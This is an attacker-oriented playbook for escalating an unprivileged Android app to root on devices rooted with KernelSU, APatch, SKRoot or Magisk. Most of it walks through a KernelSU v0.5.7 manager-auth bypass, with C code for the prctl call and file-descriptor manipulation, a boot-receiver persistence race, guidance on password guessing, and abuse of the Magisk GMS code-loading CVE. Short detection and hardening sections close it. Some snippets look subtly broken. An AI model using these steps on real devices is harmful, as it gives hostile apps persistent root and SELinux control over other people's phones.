# Android Rooting Frameworks: Manager Auth Bypass & Syscall Hook Abuse

## Scope and applicability

| Item | Detail |
|---|---|
| Target | Devices already rooted with a rooting framework (KernelSU, APatch, SKRoot, Magisk) |
| Primary case | KernelSU v0.5.7 — `prctl` hook manager authentication, FD-scan signature binding flaw |
| Secondary cases | APatch / SKRoot password-based manager auth; Magisk pre-27007 Canary CVE-2024-48336 |
| Attacker position | Local, unprivileged Android app process on the device |
| Impact | Root privileges for the attacker app, persistent `su` grant, SELinux policy manipulation |
| Out of scope | Magisk manager code-loading (covered in its own section), remote exploitation, non-rooted devices |

## KernelSU manager channel reconnaissance

**When to use:** You have an Android device you believe is rooted with KernelSU and want to confirm the syscall channel, magic constant, and command set before attempting anything else.

**Actions**

1. Confirm a rooting framework is present by checking for its artifacts and the su binary from an ADB shell.
2. Identify the framework flavour and version; the command IDs and authentication semantics differ per framework and per release.
3. Determine the magic value and command identifiers for the installed version from the framework's published header (`ksu.h` for KernelSU). KernelSU v0.5.7 uses `0xDEADBEEF`; other frameworks differ.
4. Determine whether the manager UID is already cached (i.e. the legitimate manager has already authenticated since boot). If so, the race window is closed for this boot cycle.

```bash
adb shell 'id; ls -l /system/bin/su /system/xbin/su 2>/dev/null; which su'
adb shell 'ls -d /data/adb/ksu /data/adb/ap /data/adb/sk 2>/dev/null'
adb shell 'dumpsys package me.weishu.kernelsu 2>/dev/null | head -40'
```

**Channel shape (KernelSU design)**

| Element | Value |
|---|---|
| Hooked syscall | `prctl` |
| Magic to divert to handler | `0xDEADBEEF` |
| Manager status request | `CMD_BECOME_MANAGER` |
| Version / config query | `CMD_GET_VERSION` |
| Persistent `su` grant | `CMD_ALLOW_SU` (manager-only) |
| SELinux policy | `CMD_SET_SEPOLICY` (root-only in v0.5.7) |
| Root grant | `CMD_GRANT_ROOT` |

## KernelSU v0.5.7 authentication flow (reference behaviour)

**When to use:** You need to know exactly which checks the kernel performs so you can satisfy them one by one rather than guessing.

**Actions**

1. Call `prctl(0xDEADBEEF, CMD_BECOME_MANAGER, data_dir_path, …)` from an unprivileged app process.
2. Pass the **path prefix check** — the supplied path must start with the expected prefix for the caller UID (`/data/data/`, `/data/user/`, `/`).
3. Pass the **ownership check** — the supplied path must be owned by the caller UID.
4. Pass the **APK signature check** — the kernel iterates the caller's open FDs in increasing descriptor order, and for each regular file whose path starts with `/data/app/` and ends with `/base.apk` requires the path to contain the package substring derived from the supplied data-directory path. The first candidate passing the path checks is signature-checked (APK v2 against the official manager certificate).
5. On success the kernel caches the manager UID temporarily; manager-only commands then accept that UID while other commands keep their own UID/allowlist checks.

Relevant sources in the framework: `core_hook.c` (prefix + ownership), `manager.c` (FD iteration, package check, signature call), `apk_sign.c` (APK v2 verification).

## Bypass: path-derived APK selection (the core flaw)

**When to use:** The device runs KernelSU v0.5.7 and you can execute arbitrary unprivileged app code — this is the technique that yields manager status without the manager signing key.

**Preconditions (all must hold)**

| Precondition | Why it matters |
|---|---|
| KernelSU v0.5.7 (or an equivalent build with the same FD-scan logic) | Fixed in later releases; behaviour differs per version |
| Device already rooted | The syscall hook must exist |
| Arbitrary unprivileged local code execution | You need an app process to call `prctl` |
| `current->real_parent` has UID 0 | v0.5.7 `manager.c` rejects other parents (source describes a zygote direct-child requirement) |
| Legitimate manager has not yet authenticated | Cached manager UID blocks you; win the race (e.g. right after reboot) |

**Actions**

1. Build a valid path to your own app data directory to satisfy the prefix and ownership checks (e.g. `/data/data/<your.package>`).
2. Place a **genuine** KernelSU Manager `base.apk` under a `/data/app/` path that also contains your package substring, while retaining the official manager signature.
3. Open that file so it occupies a **lower** file descriptor than your own `base.apk` FD.
4. Invoke `prctl(0xDEADBEEF, CMD_BECOME_MANAGER, <your_data_dir>, 0, &reply)`.
5. Confirm success by comparing the returned userspace result with the magic value.

**Why it works**

| Property | Consequence |
|---|---|
| Package test is a path substring check (`strstr(cwd, pkg)`), not a package-to-APK identity binding | Attacker-controlled path can steer candidate selection |
| Signature result is not bound to the installed package identity | A genuine-but-misplaced APK passes |
| FD scan is ordered by descriptor index | Ordering is attacker-influenceable |
| `open()` returns the lowest available FD | Closing low FDs first lets you control ordering |

**Auth call**

```c
#include <sys/prctl.h>
#include <stdint.h>

#define KSU_MAGIC 0xDEADBEEF
#define CMD_BECOME_MANAGER 1   /* KernelSU v0.5.7; other frameworks differ */

int become_manager(const char *my_data_dir) {
    uint32_t reply = 0;
    /* arg3: data path; arg4: unused; arg5: userspace result pointer */
    (void)prctl(KSU_MAGIC, CMD_BECOME_MANAGER,
                (unsigned long)my_data_dir, 0UL,
                (unsigned long)&reply);
    return reply == KSU_MAGIC ? 0 : -1;
}
```

## Bypass: FD ordering manipulation

**When to use:** You are staging the genuine manager APK and must guarantee it is scanned before your own `base.apk`.

**Actions**

1. Enumerate your process's FDs and identify the one pointing at your own `/data/app/*/base.apk` by walking `/proc/self/fd` symlinks.
2. Close a low-numbered FD (typically fd 0 / stdin) so the next `open()` returns that index.
3. Open the legitimate manager APK immediately, so it lands on fd 0 (or any index lower than your own `base.apk` FD).
4. Keep the FD open for the lifetime of the `CMD_BECOME_MANAGER` call — the scan runs against the live descriptor table.

**Enumerate FDs and locate `base.apk` entries**

```c
#include <dirent.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

int find_first_baseapk_fd(char out_path[PATH_MAX]) {
    DIR *d = opendir("/proc/self/fd");
    if (!d) return -1;
    struct dirent *e; char link[PATH_MAX]; char p[PATH_MAX];
    int best_fd = -1;
    while ((e = readdir(d))) {
        if (e->d_name[0] == '.') continue;
        int fd = atoi(e->d_name);
        snprintf(link, sizeof(link), "/proc/self/fd/%d", fd);
        ssize_t n = readlink(link, p, sizeof(p) - 1);
        if (n <= 0) continue;
        p[n] = '\0';
        if (strncmp(p, "/data/app/", 10) != 0) continue;
        if (!strstr(p, "/base.apk")) continue;
        if (best_fd < 0 || fd < best_fd) {
            best_fd = fd;
            snprintf(out_path, PATH_MAX, "%s", p);
        }
    }
    closedir(d);
    return best_fd;
}
```

**Force a lower-numbered FD to point at the legitimate manager APK**

```c
#include <fcntl.h>
#include <unistd.h>

void preopen_legit_manager_lowfd(const char *legit_apk_path) {
    /* Reuse stdin (fd 0) if possible so the next open() returns 0 */
    close(0);
    int fd = open(legit_apk_path, O_RDONLY);
    (void)fd; /* fd should now be 0 if available */
}
```

**Shell equivalents for triage**

```bash
adb shell 'ls -l /proc/self/fd | head -50'
adb shell 'for f in /proc/*/fd/*; do :; done' 2>/dev/null
```

## Bypass: staging the genuine manager APK under your package path

**When to use:** You need a file that satisfies all three path conditions at once: starts with `/data/app/`, ends with `/base.apk`, and contains your package string.

**Actions**

1. Bundle the legitimate (unmodified, correctly signed) KernelSU Manager APK inside your own app's payload assets.
2. At runtime, extract it to a path under your own app's private directory so the resulting path contains your package name and ends with `/base.apk`. A path under your app's lib directory satisfies the `/data/app/` prefix and your package substring.
3. Verify the resolved path satisfies the kernel's conditions before calling the syscall.
4. Open it on the lowest free FD (see FD ordering step).

**Actions to verify**

```bash
adb shell 'run-as com.example.evil ls -l /data/app/ /data/data/com.example.evil/'
```

## Privileged command abuse after manager authentication

**When to use:** `CMD_BECOME_MANAGER` returned success; now convert manager status into actual root and persistence.

**Actions**

1. Run `CMD_GRANT_ROOT` to promote the current process to root. Verify by re-checking your UID.
2. Run `CMD_ALLOW_SU` to add your package/UID to the allowlist for a persistent `su` grant.
3. Run `CMD_SET_SEPOLICY` only after root is obtained and only where the installed build supports it (v0.5.7 enforces UID 0 for this command).
4. Re-validate by relaunching a shell and confirming `su` grants root without further prompts.

| Command | Precondition in v0.5.7 | Effect |
|---|---|---|
| `CMD_BECOME_MANAGER` | path prefix + ownership + APK v2 signature | Manager UID cached |
| `CMD_GRANT_ROOT` | manager/allowlist state | Process becomes UID 0 |
| `CMD_ALLOW_SU` | manager-only | Persistent allowlist entry |
| `CMD_SET_SEPOLICY` | root-only | SELinux policy adjustment |
| `CMD_GET_VERSION` | none | Version/config query |

```bash
adb shell 'id; su -c id'
adb shell 'dumpsys package me.weishu.kernelsu | grep -A5 grant'
```

## Boot-time race and persistence

**When to use:** The legitimate manager has already authenticated and cached its UID, or you need the attack to survive reboots automatically.

**Preconditions**

- The framework caches the manager UID after a successful authentication, so the window exists only before the real manager authenticates in a given boot cycle.
- `RECEIVE_BOOT_COMPLETED` authorises receipt of `ACTION_BOOT_COMPLETED` but does not guarantee scheduling priority — do not assume you win solely by declaring the receiver.

**Actions**

1. Register a `BOOT_COMPLETED` receiver in `AndroidManifest.xml` with `android.permission.RECEIVE_BOOT_COMPLETED`.
2. On `ACTION_BOOT_COMPLETED`, immediately perform the FD-ordering and `CMD_BECOME_MANAGER` sequence.
3. Keep the payload small and start early in `onReceive` to reduce the race window.
4. Fall back to alternative triggers (package-replace, user-unlock, app-update) if the boot race is lost.

```xml
<receiver android:exported="true" android:enabled="true">
    <intent-filter>
        <action android:name="android.intent.action.BOOT_COMPLETED" />
    </intent-filter>
</receiver>
```

```bash
adb shell 'am broadcast -a android.intent.action.BOOT_COMPLETED -p com.example.evil'
```

## APatch / SKRoot: password-based manager authentication

**When to use:** The device is rooted with APatch or SKRoot rather than KernelSU, and the manager is protected by a password rather than a signature.

**Preconditions**

- A password-based manager build is installed.
- The password is guessable/bruteforceable, or the validation logic is buggy (e.g. weak hashing, no lockout, permissive comparison).

**Actions**

1. Identify the manager's authentication surface (password prompt, `su` authorisation dialog, config file).
2. Attempt offline or online password guessing against the manager; check for absence of rate limiting or lockout.
3. Test for validation weaknesses: empty password, case-insensitive or truncated comparison, non-constant-time comparison, or acceptance of a hashed/encoded equivalent.
4. Once authenticated, reuse the privileged command path available in that framework to grant persistent `su`.

```bash
adb shell 'ls -l /data/adb/ap /data/adb/sk 2>/dev/null'
adb shell 'strings /data/adb/ap/* 2>/dev/null | grep -i -E "password|passwd|auth" | head -20'
```

## Magisk: unverified GMS code loading (CVE-2024-48336)

**When to use:** The device runs a Magisk Canary build numbered below 27007 and you want to escalate a local app to root without user interaction. This is a different bug class from the KernelSU syscall path.

**Preconditions**

- Magisk Canary build **< 27007** (pre-Canary-27007 builds that load code from an unverified GMS package).
- A local, unprivileged app that can trigger the vulnerable code-loading path.

**Actions**

1. Confirm the installed Magisk build number; the flaw is fixed at/after 27007.
2. Confirm the GMS package the build loads from is not verified as a system app, which is the root of the trust failure.
3. Deliver or substitute the unverified package, then trigger Magisk's GMS-based code loading to obtain code execution in the Magisk app context.
4. Escalate from Magisk app context to root.

```bash
adb shell 'pm path com.google.android.gms'
adb shell 'dumpsys package com.google.android.gms | grep -E "flags|codePath" | head'
adb shell 'magisk -v'
```

## Detection and monitoring (blue team)

**When to use:** You defend a managed fleet and want to detect rooting frameworks or exploitation attempts.

**Actions**

1. Inventory managed devices for rooting artifacts and manager processes; alert on their presence.
2. Monitor kernel telemetry for `prctl` calls carrying suspicious magic constants (e.g. `0xDEADBEEF`) originating from app processes.
3. Alert on boot receivers from untrusted packages that immediately attempt privileged manager commands post-boot.
4. Enforce patched framework versions across the fleet and invalidate cached manager IDs on framework update.

```bash
adb shell 'ls -d /data/adb/ksu /data/adb/ap /data/adb/sk /data/adb/magisk 2>/dev/null'
adb shell 'ps -A | grep -i -E "ksu|apatch|skroot|magisk"'
```

| Signal | Meaning |
|---|---|
| `prctl` with magic `0xDEADBEEF` from an app process | Manager authentication attempt |
| App opens an APK under `/data/app/` at fd 0 immediately after boot | FD-ordering staging |
| Boot receiver that calls a root manager within seconds of boot | Race attempt |
| Framework version < 0.5.8 / Magisk Canary < 27007 | Known-vulnerable build |

## Framework hardening (for framework maintainers)

**When to use:** You maintain a rooting framework or its kernel module and want to close the FD-scan trust model.

**Actions**

1. Bind authentication to the caller's package/UID instead of arbitrary FDs: resolve the caller's package from its UID and verify it against the installed package's signature via `PackageManager`.
2. If a kernel-only design is required, use stable caller identity (task creds) and validate against a stable source of truth maintained by an init/userspace helper — never process FDs.
3. Remove path-prefix checks as an identity mechanism; they are trivially satisfied by the caller.
4. Replace static magic+args with a nonce-based challenge–response over the channel, and clear any cached manager identity at boot or on key events.
5. Prefer binder-based authenticated IPC over overloading a generic syscall.
6. Invalidate cached manager UIDs on framework update.

```bash
# Verify a patched framework rejects the FD-scan path after upgrade
adb shell 'magisk -v; ls -d /data/adb/ksu 2>/dev/null'
```

## Limitations to expect

| Limitation | Detail |
|---|---|
| Requires prior rooting | Only affects devices already rooted with a vulnerable framework |
| Requires local code execution | Attacker must run an unprivileged app process |
| Race window | Typically needs a reboot or an unauthenticated manager state; cached manager UIDs block the attack until reset |
| Framework-specific | Command IDs, magic values, and auth semantics differ across KernelSU / APatch / SKRoot / Magisk |
| Parent UID constraint | KernelSU v0.5.7 requires `current->real_parent` to have UID 0 |
